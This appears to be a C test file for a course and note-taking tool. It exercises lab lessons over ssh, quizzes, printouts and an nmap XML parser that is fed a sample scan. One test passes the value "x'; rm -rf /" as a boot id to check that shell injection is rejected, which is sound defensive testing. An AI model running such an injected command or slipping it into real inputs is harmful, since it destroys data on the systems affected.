        CHECK(stat(path, &st) != 0, "no solutions before the lesson is done or help is asked");
        char *lk = course_lesson_key(&c.lessons[0]);
        CHECK(!strcmp(lk, "first-steps.md"), "a lesson's key: %s", lk);
        course_history_add(&c, "help", lk, "Make a file", "hint");
        course_write_vault(&c, vault, 0);
        t = read_file(path);
        CHECK(t && strstr(t, "Hint: An empty file will do.") && !strstr(t, "touch /tmp/x") &&
              strstr(t, "`h` again"), "a hint asked for: in the Solutions note, not the solution");
        free(t);
        course_history_add(&c, "help", lk, "Make a file", "solution");
        course_write_vault(&c, vault, 0);
        t = read_file(path);
        CHECK(t && strstr(t, "touch /tmp/x"), "the solution asked for: there too");
        free(t);
        CourseProgress pg = { 1, 0, 1ull, "" };
        course_progress_save(&c, &pg);
        course_write_vault(&c, vault, 0);
        t = read_file(path);
        CHECK(t && strstr(t, "touch /tmp/x") && strstr(t, "Try it first"),
              "a lesson done: all its solutions");
        free(t);
        CourseHistory hh;
        course_history_load(&c, &hh);
        CHECK(hh.n == 2 && !strcmp(hh.ev[1].kind, "help") && !strcmp(hh.ev[1].v, "solution") &&
              course_step_help(&hh, lk, "Make a file") == 3u &&
              course_step_help(&hh, lk, "Look around") == 0, "the history");
        course_history_free(&hh);
        free(lk);
        course_progress_forget(&c);

        /* why a check failed */
        char why[200];
        char *tr = course_traced("test -f /x\n");
        CHECK(!strncmp(tr, "PS4='+ '\nset -x\n", 16) && strstr(tr, "test -f /x"), "traced");
        free(tr);
        course_check_reason("+ systemctl is-active -q nginx\n+ systemctl is-enabled -q nginx\n",
                            NULL, why, sizeof why);
        CHECK(!strcmp(why, "`systemctl is-enabled -q nginx` did not pass"), "reason: %s", why);
        course_check_reason("++ vgs -o x\n+ '[' 16.00m = 32.00m ']'\n", NULL, why, sizeof why);
        CHECK(!strcmp(why, "`[ 16.00m = 32.00m ]` did not pass"), "reason, a test: %s", why);
        course_check_reason("+ curl -s x\ncurl: (7) Failed to connect\n+ exit 1\n",
                            "# why: lb does not answer\ncurl x\n", why, sizeof why);
        CHECK(!strcmp(why, "lb does not answer (`curl -s x` did not pass)"),
              "reason: its why before what it printed: %s", why);
        course_check_reason("+ curl -s x\ncurl: (7) Failed to connect\n+ exit 1\n", NULL, why,
                            sizeof why);
        CHECK(!strcmp(why, "curl: (7) Failed to connect"), "reason: what it said: %s", why);
        course_check_reason("+ grep `x` y\n", NULL, why, sizeof why);
        CHECK(!strcmp(why, "`grep 'x' y` did not pass"), "reason: no backticks inside: %s", why);
        course_check_reason("", NULL, why, sizeof why);
        CHECK(!why[0], "no reason");
        course_check_reason("+ systemctl is-active -q nginx\n",
                            "  # why: nginx is not running and enabled\nsystemctl is-active -q nginx\n",
                            why, sizeof why);
        CHECK(!strcmp(why, "nginx is not running and enabled (`systemctl is-active -q nginx` did "
                      "not pass)"), "reason: its why, and the command: %s", why);
        course_check_reason("", "# why: not done yet\nfalse\n", why, sizeof why);
        CHECK(!strcmp(why, "not done yet"), "reason: its why alone: %s", why);
        char *un = course_untraced("+ a\nsaid this\n++ b\n+\n");
        CHECK(!strcmp(un, "said this\n"), "untraced: [%s]", un);
        free(un);
        snprintf(path, sizeof path, "%s/Solutions/02 Logical volumes.md", vault);
        CHECK(stat(path, &st) != 0, "no solutions note when there are none");
        snprintf(path, sizeof path, "%s/hosts/infra.md", vault);
        t = read_file(path);
        CHECK(t && strstr(t, "host: infra"), "a session note per host");
        free(t);
        snprintf(path, sizeof path, "%s/Start here.md", vault);
        t = read_file(path);
        CHECK(t && strstr(t, "## The lab's machines") && strstr(t, "- server: `ssh -F ") &&
              strstr(t, "ssh_config server`"), "Start here: the ssh command for each machine");
        free(t);
        snprintf(path, sizeof path, "%s/Lessons/02 Logical volumes.md", vault);
        t = read_file(path);
        CHECK(t && !strncmp(t, "---\n", 4) && strstr(t, "---\n> Work on **infra**") &&
              strstr(t, "ssh_config infra`."), "a lesson's note: where its work is done, after "
              "its frontmatter");
        free(t);
        /* the course changes: a note you have not edited follows it */
        char *old2 = c.lessons[1].note;
        c.lessons[1].note = xstrdup("---\ntitle: x\n---\n# Logical volumes, again\n");
        course_write_vault(&c, vault, 0);
        t = read_file(path);
        CHECK(t && strstr(t, "Logical volumes, again"), "an unedited note follows the course");
        free(t);
        put_file(vault, "Lessons/02 Logical volumes.md", "my notes\n");
        free(c.lessons[1].note);
        c.lessons[1].note = old2;
        course_write_vault(&c, vault, 0);
        t = read_file(path);
        CHECK(t && !strcmp(t, "my notes\n"), "an edited note is left alone");
        free(t);
        snprintf(path, sizeof path, "%s/hosts/infra.md", vault);
        put_file(vault, "hosts/infra.md", "infra notes\n");
        course_write_vault(&c, vault, 0);
        t = read_file(path);
        CHECK(t && !strcmp(t, "infra notes\n"), "a host note is yours once made");
        free(t);
        snprintf(path, sizeof path, "%s/Lessons/01 first steps.md", vault);
        put_file(vault, "Lessons/01 first steps.md", "mine now\n");
        course_write_vault(&c, vault, 0);
        t = read_file(path);
        CHECK(t && !strcmp(t, "mine now\n"), "kept unless fresh");
        free(t);
        course_write_vault(&c, vault, 1);
        t = read_file(path);
        CHECK(t && strstr(t, "First steps"), "fresh: written again");
        free(t);

        /* trust */
        CHECK(!course_trusted(&c), "not trusted at first");
        char *tt = course_trust_text(&c);
        CHECK(tt && strstr(tt, "192.0.2.10") && strstr(tt, "echo reset $1") &&
              strstr(tt, "test -d .") && strstr(tt, "server infra"),
              "the trust text shows ssh_config, the reset, local checks, hosts");
        free(tt);
        course_trust(&c);
        CHECK(course_trusted(&c), "trusted");
        put_file(pack, "lab/ssh_config", "Host server\n  HostName 203.0.113.5\n");
        CHECK(!course_trusted(&c), "a changed ssh_config asks again");

        /* progress */
        CourseProgress p = { 1, 0, 1, "" };
        snprintf(p.boot, sizeof p.boot, "0123abcd-0123-4567-89ab-0123456789ab");
        course_progress_save(&c, &p);
        CourseProgress q;
        course_progress_load(&c, &q);
        CHECK(q.lesson == 1 && q.step == 0 && q.done == 1 && !strcmp(q.boot, p.boot),
              "progress round trip");
        p.step = 40;
        p.done = ~0ull;
        p.boot[0] = '\0';
        course_progress_save(&c, &p);
        course_progress_load(&c, &q);
        CHECK(q.step == 1 && q.done == 3 && !q.boot[0], "progress clamped to the course");
        course_progress_forget(&c);
        course_progress_load(&c, &q);
        CHECK(q.lesson == 0 && q.step == 0 && q.done == 0, "forgotten");

        /* commands */
        StrVec a = {0};
        course_remote_argv(&c, "ssh", "server", "/run/x", &a);
        Buf j = {0};
        for (size_t i = 0; i < a.len; i++) {
            buf_adds(&j, a.items[i]);
            buf_adds(&j, "|");
        }
        CHECK(j.s && strstr(j.s, "ssh|-F|") && strstr(j.s, "BatchMode=yes") &&
              strstr(j.s, "ControlPath=/run/x/cm-%C") && strstr(j.s, "|-T|--|server|sudo -n bash -s|"),
              "remote argv: %s", j.s ? j.s : "");
        buf_free(&j);
        sv_free(&a);
        course_remote_argv(&c, "/usr/bin/other-ssh --x", "server", NULL, &a);
        CHECK(a.len == 4 && !strcmp(a.items[1], "--x") && !strcmp(a.items[2], "server"),
              "not ssh: its words, the host, the shell");
        sv_free(&a);
        CHECK(course_reset_argv(&c, &c.lessons[0], &a) != 0, "no lab: no reset");
        CHECK(course_reset_argv(&c, &c.lessons[1], &a) == 0 && a.len == 5 &&
              !strcmp(a.items[4], "storage"), "the reset with the lab as $1");
        sv_push(&a, NULL);
        Buf o = {0};
        int rst = course_run(a.items, c.dir, NULL, 10, &o);
        CHECK(rst == 126 || rst == 0, "reset runs (%d)", rst);   /* (lab/reset is not executable) */
        a.len--;
        sv_free(&a);
        buf_free(&o);

        char *rs = course_rebooted_script("0123abcd-0123-4567-89ab-0123456789ab", "true\n");
        CHECK(rs && strstr(rs, "!= '0123abcd-0123-4567-89ab-0123456789ab'") && strstr(rs, "true"),
              "rebooted script");
        free(rs);
        CHECK(!course_rebooted_script("x'; rm -rf /", NULL), "a boot id is checked");
        CHECK(course_is_boot_id("0123abcd0123456789ab0123456789ab"), "a boot id without dashes");
        course_free(&c);
    }

    /* running apart */
    {
        StrVec a = {0};
        course_local_argv(&a);
        sv_push(&a, NULL);
        Buf o = {0};
        int st = course_run(a.items, "/", "echo hi; pwd; echo err >&2; exit 3\n", 10, &o);
        CHECK(st == 3 && o.s && strstr(o.s, "hi\n/\n") && strstr(o.s, "err"),
              "course_run: status, output, errors, cwd (%d)", st);
        buf_free(&o);
        st = course_run(a.items, NULL, "sleep 30\n", 1, &o);
        CHECK(st == -2, "a timeout stops it (%d)", st);
        buf_free(&o);
        CourseRun r;
        CHECK(course_run_start(&r, a.items, NULL, "sleep 0.3; echo done\n", 10) == 0, "start");
        int got = course_run_poll(&r, 0, &st);
        CHECK(got == 0, "still running");
        got = course_run_poll(&r, 1, &st);
        CHECK(got == 1 && st == 0 && strstr(r.out.s, "done"), "then done");
        course_run_stop(&r);
        CHECK(course_run_start(&r, a.items, NULL, "sleep 30\n", 0) == 0, "start");
        course_run_stop(&r);
        CHECK(r.pid == -1, "stopped");
        a.len--;
        sv_free(&a);
        char *bad[] = { "/no/such/program", NULL };
        st = course_run(bad, NULL, NULL, 5, &o);
        CHECK(st == 127, "a program that is not there: 127 (%d)", st);
        buf_free(&o);
    }

    /* what a pack may not be */
    char p2[700];
    snprintf(p2, sizeof p2, "%s/bad", dir);
    CHECK(load_err(p2, "No such file"), "no folder");
    put_file(p2, "x", "");
    CHECK(load_err(p2, "no course.md"), "no course.md");
    put_file(p2, "course.md", "---\ncourse: ../x\ntitle: t\n---\n");
    CHECK(load_err(p2, "course: is its name"), "a name with a path in it");
    put_file(p2, "course.md", "---\ncourse: ok\ntitle: t\nssh_config: ../../etc/x\n---\n");
    CHECK(load_err(p2, "inside the course"), "ssh_config outside the pack");
    put_file(p2, "course.md", "---\ncourse: ok\ntitle: t\nhosts: [a, 'b c']\n---\n");
    CHECK(load_err(p2, "not a host's name"), "a host with a space");
    put_file(p2, "course.md", "---\ncourse: ok\ntitle: t\nhosts: [a]\n---\n");
    CHECK(load_err(p2, "no lessons folder"), "no lessons");
    put_file(p2, "lessons/01.md", "## A\nSay.\n```check\n```\n");
    CHECK(load_err(p2, "the check is empty"), "an empty check");
    put_file(p2, "lessons/01.md", "```check\ntrue\n```\n## A\nSay.\n");
    CHECK(load_err(p2, "before the first step"), "a check before any step");
    put_file(p2, "lessons/01.md", "## A\nSay.\n```check host=zzz\ntrue\n```\n");
    CHECK(load_err(p2, "not one of the course's hosts"), "an unknown host");
    put_file(p2, "lessons/01.md", "## A\nSay.\n```check sometimes\ntrue\n```\n");
    CHECK(load_err(p2, "a check takes"), "an unknown word");
    put_file(p2, "lessons/01.md", "## A\nSay.\n```check\ntrue\n```\n```check\ntrue\n```\n");
    CHECK(load_err(p2, "one check"), "two checks");
    put_file(p2, "lessons/01.md", "## A\nSay.\n```setup\ntrue\n```\n");
    CHECK(load_err(p2, "setup goes before"), "a setup in a step");
    put_file(p2, "lessons/01.md", "```setup local\ntrue\n```\n## A\nSay.\n");
    CHECK(load_err(p2, "a setup host=NAME"), "a local setup");
    put_file(p2, "lessons/01.md", "## A\nSay.\n```check\ntrue\n");
    CHECK(load_err(p2, "not closed"), "an open block");
    put_file(p2, "lessons/01.md", "## A\n```check\ntrue\n```\n");
    CHECK(load_err(p2, "says nothing"), "a step with no words");
    put_file(p2, "lessons/01.md", "Just text.\n");
    CHECK(load_err(p2, "no steps"), "no steps");
    put_file(p2, "lessons/01.md", "---\nlab: a b\n---\n## A\nSay.\n");
    CHECK(load_err(p2, "lab:"), "a lab with a space");
    {
        Buf big = {0};
        buf_adds(&big, "## A\n");
        for (int i = 0; i < 80; i++)
            buf_adds(&big, "ten words of prose that go on and on.\n");
        put_file(p2, "lessons/01.md", big.s);
        buf_free(&big);
    }
    CHECK(load_err(p2, "more than 700"), "a step too long for the box");
    put_file(p2, "lessons/01.md", "## A\nSay.\n");
    {
        Course ok;
        char e2[300];
        CHECK(course_load(p2, &ok, e2, sizeof e2) == 0 && ok.lessons[0].steps[0].kind == CHECK_NONE,
              "a small pack loads: %s", e2);
        if (ok.dir)
            course_free(&ok);
    }

    if (keep) {
        setenv("XDG_STATE_HOME", keep, 1);
        free(keep);
    } else {
        unsetenv("XDG_STATE_HOME");
    }
    char cmd[700];
    snprintf(cmd, sizeof cmd, "rm -rf '%s'", dir);
    if (system(cmd) != 0)
        CHECK(0, "cleanup");
}

/* --- a course's quiz --- */

static int quiz_with(const Course *c, const CourseExam *e, const char *answers, int practice,
                     const char *vault, char *out, size_t outlen)
{
    FILE *in = fmemopen((void *)answers, strlen(answers), "r");
    FILE *o = tmpfile();
    QuizOpts qo = { .count = 0, .minutes = -1, .practice = practice, .seed = 1,
                    .ssh_command = "ssh", .local_ok = 1, .ssh_ok = 1, .vault = vault };
    int pct = course_quiz(c, e, &qo, in, o);
    rewind(o);
    size_t n = fread(out, 1, outlen - 1, o);
    out[n] = '\0';
    fclose(in);
    fclose(o);
    return pct;
}

static void test_quiz(void)
{
    char dir[] = "/tmp/cnotes-quiz-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    char pack[600], vault[600], path[900], qstate[600];
    snprintf(pack, sizeof pack, "%s/pack", dir);
    snprintf(vault, sizeof vault, "%s/vault", dir);
    snprintf(qstate, sizeof qstate, "%s/state", dir);
    char *keep_state = getenv("XDG_STATE_HOME") ? xstrdup(getenv("XDG_STATE_HOME")) : NULL;
    setenv("XDG_STATE_HOME", qstate, 1);
    put_file(pack, "course.md", "---\ncourse: q\ntitle: Q course\nhosts: [lb, app]\n---\nHi.\n");
    put_file(pack, "lessons/01.md", "## A\nSay.\n");
    put_file(pack, "questions/01-one.md",
             "---\nexam: First exam\ncount: 1\nminutes: 5\npass: 70\nlab: clean\n---\n"
             "The intro.\n\n```setup host=app\nmkdir -p /x\n```\n\n"
             "## Which is even?\n\n```text\nsome code\n```\n\n- [ ] 3\n- [x] 4\n- [ ] 5\n\n"
             "> Because\n> it divides.\n>\n> A second paragraph.\n");
    put_file(pack, "questions/02-two.md",
             "---\nexam: Second exam\n---\n"
             "## Pick two\n* [x] a\n* [ ] b\n* [X] c\n\n"
             "## Do it\nOn app.\n\n```check host=app\ntest -d /y\n```\n\n```solution host=app\nmkdir /y\n```\n"
             "## Here\n```check local\ntrue\n```\n"
             "## There\n```check host=app\ntrue\n```\n```solution\ntrue\n```\n");
    Course c;
    char err[400] = "";
    int rc = course_load(pack, &c, err, sizeof err);
    CHECK(rc == 0, "course_load with questions: %s", err);
    if (rc == 0) {
        CHECK(c.nexams == 2, "two exams");
        const CourseExam *e = &c.exams[0];
        CHECK(!strcmp(e->name, "First exam") && e->count == 1 && e->minutes == 5 && e->pass == 70 &&
              !strcmp(e->lab, "clean") && !strcmp(e->host, "lb"), "exam frontmatter");
        CHECK(e->setup && !strcmp(e->setup, "mkdir -p /x\n") && !strcmp(e->setup_host, "app"),
              "exam setup");
        CHECK(e->intro && !strcmp(e->intro, "The intro."), "intro: %s", e->intro ? e->intro : "");
        CHECK(e->nitems == 1 && e->ntasks == 0, "one item");
        const CourseItem *it = &e->items[0];
        CHECK(it->kind == ITEM_CHOICE && it->options.len == 3 && it->correct == 2u,
              "a question: options, the right one");
        CHECK(strstr(it->text, "Which is even?\n") == it->text && strstr(it->text, "some code") &&
              !strstr(it->text, "[x]") && !strstr(it->text, "Because"), "its text: %s", it->text);
        CHECK(it->explain && !strcmp(it->explain, "Because it divides.\n\nA second paragraph."),
              "its explanation: [%s]", it->explain ? it->explain : "");
        const CourseExam *e2 = &c.exams[1];
        CHECK(e2->nitems == 4 && e2->ntasks == 3 && e2->count == 0 && e2->minutes == 0,
              "second exam: 4 items, 3 tasks");
        CHECK(!strcmp(e2->items[3].host, "app") && !strcmp(e2->items[3].sol_host, "lb"),
              "a solution runs on the exam's host, not its check's: %s",
              e2->items[3].sol_host ? e2->items[3].sol_host : "(none)");
        CHECK(e2->items[0].correct == 5u, "choose two: a and c (* and X)");
        CHECK(e2->items[1].kind == ITEM_TASK && !strcmp(e2->items[1].host, "app") &&
              !strcmp(e2->items[1].sol_host, "app") && !strcmp(e2->items[1].check, "test -d /y\n"),
              "a task on app");
        CHECK(e2->items[2].kind == ITEM_TASK && e2->items[2].local && !e2->items[2].solution,
              "a local task");
        CHECK(course_find_exam(&c, "first") == 0 && course_find_exam(&c, "SECOND EXAM") == 1 &&
              course_find_exam(&c, "exam") == -1 && course_find_exam(&c, "02-two") == 1 &&
              course_find_exam(&c, "nope") == -1, "find an exam");
        char *tt = course_trust_text(&c);
        CHECK(tt && strstr(tt, "questions/02-two.md") && strstr(tt, "true"),
              "the trust text has the exam's local check");
        free(tt);

        /* a quiz of one question (count: 1), no lab needed */
        CourseExam one = *e;
        one.lab = NULL;
        one.setup = NULL;
        char out[8192];
        int pct = quiz_with(&c, &one, "\nb\n", 0, vault, out, sizeof out);
        CHECK(pct == 100 && strstr(out, "1 of 1 right (100%)") && strstr(out, "passed") &&
              strstr(out, "5:00 left") && strstr(out, "  b) 4"), "right: 100%%: %s", out);
        CHECK(strstr(out, "records/Quiz First exam "), "a record is kept");
        pct = quiz_with(&c, &one, "\nz\nA\n", 0, NULL, out, sizeof out);
        CHECK(pct == 0 && strstr(out, "Letters from a to c.") && strstr(out, "you: a · right: b") &&
              strstr(out, "Because it divides.") && strstr(out, "not yet"), "wrong: 0%%: %s", out);
        pct = quiz_with(&c, &one, "\n\n", 0, NULL, out, sizeof out);
        CHECK(pct == 0 && strstr(out, "you: - · right: b"), "skipped");
        pct = quiz_with(&c, &one, "q\n", 0, NULL, out, sizeof out);
        CHECK(pct == -1, "q before it starts");
        pct = quiz_with(&c, &one, "\nb\n", 1, NULL, out, sizeof out);
        CHECK(pct == 100 && strstr(out, "Right.") && strstr(out, "Practice") &&
              !strstr(out, "left"), "practice: said at once, no clock");
        pct = quiz_with(&c, &one, "\nc\n", 1, NULL, out, sizeof out);
        CHECK(pct == 0 && strstr(out, "Not quite: b."), "practice: wrong, said");

        /* the history: --progress and --review */
        CourseHistory qh;
        course_history_load(&c, &qh);
        int quizzes = 0, items = 0;
        for (size_t i = 0; i < qh.n; i++) {
            quizzes += !strcmp(qh.ev[i].kind, "quiz");
            items += !strcmp(qh.ev[i].kind, "item") && !strcmp(qh.ev[i].a, "01-one.md") &&
                     !strcmp(qh.ev[i].b, "Which is even?");
        }
        course_history_free(&qh);
        CHECK(quizzes == 5 && items == 4, "each quiz, and each answered item, in the history: %d, %d", quizzes,
              items);
        FILE *rf = tmpfile();
        course_report(&c, rf);
        rewind(rf);
        size_t rn = fread(out, 1, sizeof out - 1, rf);
        out[rn] = '\0';
        fclose(rf);
        CHECK(strstr(out, "Q course: how ready you are") && strstr(out, "Lessons: 0 of 1 done") &&
              strstr(out, "First exam: last 0%, best 100% (3 tries), passed") &&
              strstr(out, "Second exam: not taken yet") && strstr(out, "1 missed question to review"),
              "--progress: %s", out);
        QuizOpts ro = { .seed = 1, .ssh_command = "ssh" };
        FILE *ri = fmemopen((void *)"\nb\n", 3, "r"), *ro2 = tmpfile();
        CHECK(course_review(&c, -1, &ro, ri, ro2) == 0, "a review runs");
        rewind(ro2);
        rn = fread(out, 1, sizeof out - 1, ro2);
        out[rn] = '\0';
        fclose(ri);
        fclose(ro2);
        CHECK(strstr(out, "Review") && strstr(out, "Which is even?") && strstr(out, "Right."),
              "--review asks what was missed: %s", out);
        ri = fmemopen((void *)"\nb\n", 3, "r");
        ro2 = tmpfile();
        course_review(&c, 0, &ro, ri, ro2);
        fclose(ri);
        fclose(ro2);
        ri = fmemopen((void *)"\n", 1, "r");
        ro2 = tmpfile();
        course_review(&c, -1, &ro, ri, ro2);
        rewind(ro2);
        rn = fread(out, 1, sizeof out - 1, ro2);
        out[rn] = '\0';
        fclose(ri);
        fclose(ro2);
        CHECK(strstr(out, "Nothing to review"), "right twice in a row: reviewed: %s", out);
        rf = tmpfile();
        course_report(&c, rf);
        rewind(rf);
        rn = fread(out, 1, sizeof out - 1, rf);
        out[rn] = '\0';
        fclose(rf);
        CHECK(strstr(out, "(3 tries)") && !strstr(out, "to review"),
              "reviews do not count as tries: %s", out);

        /* the record */
        snprintf(path, sizeof path, "%s/records", vault);
        DIR *d = opendir(path);
        int found = 0;
        for (struct dirent *de; d && (de = readdir(d)) != NULL; ) {
            if (strncmp(de->d_name, "Quiz First exam ", 16))
                continue;
            snprintf(path, sizeof path, "%s/records/%s", vault, de->d_name);
            char *t = read_file(path);
            found = t && strstr(t, "# Quiz: First exam,") && strstr(t, "1 of 1 right (100%)") &&
                    strstr(t, "Nothing missed.") && strstr(t, "Pass mark 70%: passed.");
            free(t);
        }
        if (d)
            closedir(d);
        CHECK(found, "the record's text");

        /* choose two, with the questions only */
        CourseExam two = *e2;
        two.nitems = 1;
        two.ntasks = 0;
        pct = quiz_with(&c, &two, "\nc, A\n", 0, NULL, out, sizeof out);
        CHECK(pct == 100, "two letters, any order, a comma: %s", out);
        pct = quiz_with(&c, &two, "\na\n", 0, NULL, out, sizeof out);
        CHECK(pct == 0 && strstr(out, "right: ac"), "one of two is wrong");

        /* a local task: graded at the end (true: passes) */
        CourseExam loc = *e2;
        loc.items = &e2->items[2];
        loc.nitems = 1;
        loc.ntasks = 1;
        pct = quiz_with(&c, &loc, "\n\n", 0, NULL, out, sizeof out);
        CHECK(pct == 100 && strstr(out, "On this computer.") && strstr(out, "Grading the tasks"),
              "a local task, graded: %s", out);
        pct = quiz_with(&c, &loc, "\ns\nx\n\n", 1, NULL, out, sizeof out);
        CHECK(pct == 100 && strstr(out, "(This one is done on this computer.)") &&
              strstr(out, "s, Enter, n or q.") && strstr(out, "Done."), "practice: a task checked");
        course_free(&c);
    }
    if (keep_state) {
        setenv("XDG_STATE_HOME", keep_state, 1);
        free(keep_state);
    } else {
        unsetenv("XDG_STATE_HOME");
    }

    /* what a question file may not be */
    char p2[700];
    snprintf(p2, sizeof p2, "%s/bad", dir);
    put_file(p2, "course.md", "---\ncourse: b\ntitle: B\nhosts: [lb]\n---\n");
    put_file(p2, "lessons/01.md", "## A\nSay.\n");
    put_file(p2, "questions/01.md", "## Q\n- [x] a\n```check\ntrue\n```\n");
    CHECK(load_err(p2, "not both"), "options and a check");
    put_file(p2, "questions/01.md", "## Q\n- [ ] a\n- [ ] b\n");
    CHECK(load_err(p2, "no option is marked right"), "no right option");
    put_file(p2, "questions/01.md", "## Q\n- [x] a\n");
    CHECK(load_err(p2, "two options or more"), "one option");
    put_file(p2, "questions/01.md", "## Q\nJust words.\n");
    CHECK(load_err(p2, "two options or more"), "nothing to answer");
    put_file(p2, "questions/01.md", "## Q\n```solution\ntrue\n```\n- [x] a\n- [ ] b\n");
    CHECK(load_err(p2, "a solution, but no check"), "a solution in a question");
    put_file(p2, "questions/01.md",
             "## Q\n- [x] a\n- [ ] b\n- [ ] c\n- [ ] d\n- [ ] e\n- [ ] f\n- [ ] g\n- [ ] h\n- [ ] i\n");
    CHECK(load_err(p2, "more than 8 options"), "nine options");
    put_file(p2, "questions/01.md", "---\ncount: x\n---\n## Q\n- [x] a\n- [ ] b\n");
    CHECK(load_err(p2, "whole numbers"), "count: x");
    put_file(p2, "questions/01.md", "---\npass: 101\n---\n## Q\n- [x] a\n- [ ] b\n");
    CHECK(load_err(p2, "whole numbers"), "pass: 101");
    put_file(p2, "questions/01.md", "---\nreboot: lb\n---\n## Q\n- [x] a\n- [ ] b\n");
    CHECK(load_err(p2, "reboot: is for exams with tasks"), "reboot without tasks");
    put_file(p2, "questions/01.md", "---\nreboot: nas\n---\n## Q\n- [x] a\n- [ ] b\n");
    CHECK(load_err(p2, "not one of the course's hosts"), "reboot an unknown host");
    put_file(p2, "questions/01.md", "## Q\n```check rebooted\ntrue\n```\n");
    CHECK(load_err(p2, "takes local or host=NAME"), "rebooted is for lessons");
    put_file(p2, "questions/01.md", "## Q\n```check\ntrue\n```\n```setup\nx\n```\n");
    CHECK(load_err(p2, "setup goes before the first item"), "a setup in an item");
    put_file(p2, "questions/01.md", "Only an intro.\n");
    CHECK(load_err(p2, "no items"), "no items");
    put_file(p2, "questions/01.md", "## Q\n```check\ntrue\n```\n```check\ntrue\n```\n");
    CHECK(load_err(p2, "one check"), "two checks");
    put_file(p2, "questions/01.md", "## Q\n```check\n```\n");
    CHECK(load_err(p2, "the block is empty"), "an empty check");

    char cmd[700];
    snprintf(cmd, sizeof cmd, "rm -rf '%s'", dir);
    if (system(cmd) != 0)
        CHECK(0, "cleanup");
}

static char *paper(const char *note, size_t from, size_t to)
{
    Buf b = {0};
    PrintOpts po = { 40, from, to };
    printout("Note", note, 0, &po, &b);
    return b.s ? b.s : xstrdup("");
}

static void test_printout(void)
{
    char *p = paper("# Big\n\nText with **bold** and [[A#B|words]] and [[C#D]].\n", 0, 0);
    CHECK(!strcmp(p, "Note\n====\n\nBig\n===\n\nText with bold and words and C > D.\n"), "%s", p);
    free(p);
    p = paper("- [ ] a task whose words go past the edge of the page here\n", 0, 0);
    CHECK(strstr(p, "  [ ] a task whose words go past the\n      edge of the page here\n") != NULL,
          "%s", p);
    free(p);
    p = paper("[site](https://x.example/a \"t\") [same](https://y.example) https://z\n", 0, 0);
    CHECK(strstr(p, "site (https://x.example/a) same\n(https://y.example) https://z") != NULL,
          "%s", p);
    free(p);
    p = paper("a\x1b[31mred\x07\tend\n", 0, 0);
    CHECK(strstr(p, "a[31mred end") != NULL && !strchr(p, 0x1b) && !strchr(p, 0x07), "%s", p);
    free(p);
    p = paper("one\ntwo\nthree\n", 2, 2);
    CHECK(!strcmp(p, "Note (lines 2-2)\n================\n\ntwo\n"), "%s", p);
    free(p);
    p = paper("```\ncode # not a heading\n```\n# Real\n", 0, 0);
    CHECK(strstr(p, "    code # not a heading\n") && strstr(p, "Real\n===="), "%s", p);
    free(p);
    p = paper("snake_case_name 2 * 3 a~b ==hi==\n", 0, 0);
    CHECK(strstr(p, "snake_case_name 2 * 3 a~b hi") != NULL, "%s", p);
    free(p);
    /* 3000 links nested in each other's words: the nesting limit holds */
    Buf deep = {0};
    for (int i = 0; i < 3000; i++)
        buf_adds(&deep, "[");
    buf_adds(&deep, "x");
    for (int i = 0; i < 3000; i++)
        buf_adds(&deep, "](u)");
    buf_adds(&deep, "\n");
    p = paper(deep.s, 0, 0);
    CHECK(strlen(p) > 0, "deep links");
    free(p);
    buf_free(&deep);
    size_t a = 0, b = 0;
    CHECK(printout_range("12-40", &a, &b) == 0 && a == 12 && b == 40, "range");
    CHECK(printout_range("7", &a, &b) == 0 && a == 7 && b == 7, "one line");
    CHECK(printout_range("7-", &a, &b) == 0 && a == 7 && b == 0, "to the end");
    CHECK(printout_range("0", &a, &b) < 0 && printout_range("9-3", &a, &b) < 0 &&
          printout_range("-3", &a, &b) < 0 && printout_range("3-x", &a, &b) < 0 &&
          printout_range("", &a, &b) < 0, "bad ranges");
}

static void test_nmapxml(void)
{
    static const char x1[] =
        "<?xml version=\"1.0\"?>\n<!DOCTYPE nmaprun>\n<!-- a <comment> -->\n"
        "<nmaprun args=\"nmap -sV -oA out 10.0.0.5\" start=\"1000\" version=\"7.94\">\n"
        "<scaninfo type=\"syn\" protocol=\"tcp\" services=\"1-1000,3389\"/>\n"
        "<scaninfo type=\"udp\" protocol=\"udp\" services=\"53,161\"/>\n"
        "<hosthint><status state=\"up\"/><address addr=\"10.0.0.99\" addrtype=\"ipv4\"/></hosthint>\n"
        "<host starttime=\"1001\"><status state=\"up\" reason=\"arp-response\"/>\n"
        "<address addr=\"10.0.0.5\" addrtype=\"ipv4\"/><address addr=\"fe80::1\" addrtype=\"ipv6\"/>\n"
        "<address addr=\"00:11:22:33:44:55\" addrtype=\"mac\" vendor=\"Dell &amp; Co\"/>\n"
        "<hostnames><hostname name=\"web01.a.com\" type=\"PTR\"/><hostname name=\"web01.a.com\" type=\"user\"/></hostnames>\n"
        "<ports><extraports state=\"closed\" count=\"997\"><extrareasons reason=\"reset\" count=\"997\" proto=\"tcp\"/></extraports>\n"
        "<port protocol=\"tcp\" portid=\"22\"><state state=\"open\" reason=\"syn-ack\" reason_ttl=\"63\"/>"
        "<service name=\"ssh\" product=\"OpenSSH\" version=\"9.6\" extrainfo=\"protocol 2.0\" method=\"probed\" conf=\"10\">"
        "<cpe>cpe:/a:openbsd:openssh:9.6</cpe></service>"
        "<script id=\"ssh-hostkey\" output=\"&#xa;  256 aa (ECDSA)&#x1b;[0m&#10;&lt;x&gt;\"><elem>z</elem></script></port>\n"
        "<port protocol=\"udp\" portid=\"53\"><state state=\"open|filtered\" reason=\"no-response\" reason_ttl=\"0\"/>"
        "<service name=\"domain\" method=\"table\" conf=\"3\"/></port>\n"
        "</ports><os><osmatch name=\"Linux 5.X\" accuracy=\"96\"><osclass><cpe>cpe:/o:linux</cpe></osclass></osmatch></os>\n"
        "<uptime seconds=\"86400\" lastboot=\"Mon\"/><distance value=\"2\"/>\n"
        "<hostscript><script id=\"smb-os-discovery\" output=\"OS: x\"/></hostscript>\n"
        "<trace><hop ttl=\"1\" ipaddr=\"10.0.0.1\" rtt=\"0.50\" host=\"gw\"/></trace>\n"
        "</host>\n<runstats><finished time=\"1009\" summary=\"done\" exit=\"success\"/>"
        "<hosts up=\"1\" down=\"0\" total=\"1\"/></runstats></nmaprun>\n";
    NmRun r;
    char err[200];
    CHECK(nm_parse(x1, sizeof x1 - 1, &r, err, sizeof err) == 0, "parses (%s)", err);
    CHECK(r.complete && r.start == 1000 && r.end == 1009 && !strcmp(r.version, "7.94") && r.up == 1,
          "run facts");
    CHECK(!strcmp(r.args, "nmap -sV -oA out 10.0.0.5"), "args (%s)", r.args);
    CHECK(r.nhosts == 1, "the hosthint is not a host (%zu)", r.nhosts);
